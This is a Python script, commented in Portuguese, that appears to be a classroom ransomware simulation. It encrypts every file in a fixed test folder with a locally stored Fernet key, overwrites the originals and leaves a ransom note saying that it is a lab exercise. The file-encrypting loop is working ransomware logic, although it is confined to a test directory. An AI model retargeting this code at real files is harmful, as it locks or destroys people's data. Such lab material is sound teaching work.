from pathlib import Path
from cryptography.fernet import Fernet

BASE_DIR = Path(__file__).resolve().parent
ALVO_DIR = BASE_DIR / "arquivos_teste"
CHAVE_PATH = BASE_DIR / "chave.key"
ARQUIVOS_IGNORADOS = {"LEIA_ME_RESGATE.txt"}


def carregar_chave(caminho_chave: Path) -> bytes:
    if not caminho_chave.exists():
        raise FileNotFoundError(
            "Chave não encontrada. Execute 'gerar_chave.py' antes da simulação."
        )
    return caminho_chave.read_bytes()


def criptografar_pasta(pasta_alvo: Path, chave: bytes) -> None:
    if not pasta_alvo.exists() or not pasta_alvo.is_dir():
        raise NotADirectoryError(f"Diretório alvo inválido: {pasta_alvo}")

    fernet = Fernet(chave)
    total_criptografados = 0

    # rglob("*") varre apenas a pasta_alvo definida explicitamente
    for arquivo in pasta_alvo.rglob("*"):
        if not arquivo.is_file():
            continue
        if arquivo.name in ARQUIVOS_IGNORADOS:
            continue

        conteudo_original = arquivo.read_bytes()
        conteudo_cifrado = fernet.encrypt(conteudo_original)
        arquivo.write_bytes(conteudo_cifrado)
        total_criptografados += 1
        print(f"[CRIPTOGRAFADO] {arquivo.name}")

    gerar_nota_resgate(pasta_alvo, total_criptografados)


def gerar_nota_resgate(pasta_alvo: Path, total_arquivos: int) -> None:
    nota = pasta_alvo / "LEIA_ME_RESGATE.txt"
    texto = (
        "=== SIMULAÇÃO EDUCACIONAL DE RANSOMWARE (AMBIENTE CONTROLADO) ===\n\n"
        f"Total de arquivos cifrados nesta pasta de teste: {total_arquivos}\n"
        "Em um ataque real, seus arquivos teriam sido criptografados sem cópia\n"
        "disponível e acompanhados de exigência financeira.\n\n"
        "Para restaurar os arquivos deste laboratório, execute o script\n"
        "'descriptografar_sim.py' utilizando a chave gerada no experimento.\n"
    )
    nota.write_text(texto, encoding="utf-8")
    print(f"[!] Nota de resgate gerada em: {nota.resolve()}")


if __name__ == "__main__":
    chave_fernet = carregar_chave(CHAVE_PATH)
    criptografar_pasta(ALVO_DIR, chave_fernet)
